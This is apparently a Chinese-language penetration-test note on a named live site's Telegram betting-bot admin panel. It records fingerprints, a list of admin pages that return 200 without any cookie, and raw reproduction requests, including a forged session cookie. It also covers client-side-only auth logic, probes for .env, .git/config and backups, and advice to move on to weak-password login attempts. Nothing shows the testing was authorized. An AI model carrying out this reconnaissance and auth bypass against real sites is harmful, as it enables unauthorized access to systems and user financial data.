# cc.faka88.shop — TelegramBot-kuaisan Admin V2.0 管理后台页面级鉴权缺失

## 0. 指纹
- 首页标题/侧边栏：`TelegramBot-kuaisan Admin V2.0`、`超级管理员`
- 模板：layui（table/侧边栏），页面为静态 .html，页面内用 `url + '/table/xxx'`、`buildAdminUrl('/xxx')` 拼 API
- 入口：默认 vhost（本例 `cc.<主域>`），与主业务站同机同 IP，靠 Host 分流
- 反代：`/api` → 上游 `admin.shaizi.xyz`（Cloudflare 前置）

## 1. 完整管理页清单（匿名全部 200，无 Cookie）
| 路径 | 含义 | 实测 |
|---|---|---|
| /index.html | 后台框架/侧边栏 | 200 10441B |
| /manage_users.html | 用户管理（telegramid/name/balance/register_time） | 200 20994B |
| /manage_pay.html | 充值管理 | 200 16062B |
| /manage_withdrawal.html | 提现管理 | 200 |
| /manage_bet.html | 投注管理 | 200 |
| /manage_draw.html、/manage_recharge.html、/manage_recharge_apply.html、/manage_withdraw_apply.html | 开奖 / 充值申请 / 提现申请 | 200 |
| /manage_user.html（对照，不存在） | — | 404 479B |

侧边栏 HTML 里可以直接枚举全部菜单，不用猜。

## 2. 复现请求（原始形状）
```
GET /manage_users.html HTTP/2
Host: cc.faka88.shop
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
（不带任何 Cookie）

HTTP/2 200
content-type: text/html
content-length: 20994
```
正文含：`telegramid`、`name`、`balance`、`register_time` 列定义，以及 `url + '/table/users'` 等接口拼接。

```
GET /index.html HTTP/2
Host: cc.faka88.shop
（不带任何 Cookie）
→ 200 10441B，含「TelegramBot-kuaisan Admin V2.0」「超级管理员」及 manage_pay.html / manage_withdrawal.html / manage_users.html / manage_bet.html 全部菜单
```

伪造 session 无差异：
```
GET /manage_users.html HTTP/2
Host: cc.faka88.shop
Cookie: session=anything123
→ 200 20994B（与无 Cookie 完全一致）
```

## 3. 鉴权逻辑（js/auth-check.js，4532B，匿名可读）
```js
var token = getSessionToken();          // $.cookie('session')
if (!token) redirectLogin('请先登录');
$.ajax({ url: buildAdminUrl('/login/check'), type: 'GET',
         data: { cookie: token, token: token },
         error: function(xhr){ if (xhr.status === 403) redirectLogin(...); },
         success: function(r){ if (r.status === 0) redirectLogin(...); } });
$.ajaxPrefilter(function(o){ /* 给每个业务请求追加 cookie=<session>&token=<session> */ });
```
要点：
- 判定只发生在浏览器里，服务端对 **页面** 不做任何拦截；
- 只有 `403` 或 JSON `status === 0` 才跳登录，**502/500 不跳**（这就是为什么上游挂了页面照样能看）；
- cookie 与 token 传同一个值，没有签名、没有服务端会话校验可依赖。

## 4. 数据面现状（决定能拿到多少）
```
GET /api/login/check?cookie=x&token=x HTTP/2
Host: cc.faka88.shop
→ HTTP/2 502
content-type: text/plain; charset=UTF-8
content-length: 16
body: error code: 502
```
`/api/login/username`、`/api/table/users`、`/api/chart/jr` 同样 502（三次重试、三个 CF colo 一致）。结论边界：本次只成立「后台界面 + 全部管理路由/接口结构非预期暴露」，业务数据读取未实现。

## 5. 顺带排除项（都 404，不要再花时间）
- `config.js` 只有 `url = '/api'`，无凭据
- 全部 JS/HTML grep 无 token/密码/密钥
- `.env`、`.git/config`、备份文件、phpinfo 全 404

## 6. 边界与失败原因
| 现象 | 原因 |
|---|---|
| 管理页全 200 但无后台字段 | 命中通用 SPA 外壳/catch-all，必须做 404 阴性对照 |
| 只返回登录页 | 该 vhost 是另一套带服务端鉴权的后台，换子域/Host |
| 页面 200、/api 全 502 | 上游 admin.<域> 已死，只能算界面暴露（low） |
| /api 通但 table 接口 401/status=0 | 数据面有真鉴权，此时应转为找登录/弱口令路径，而不是继续声明未授权读取 |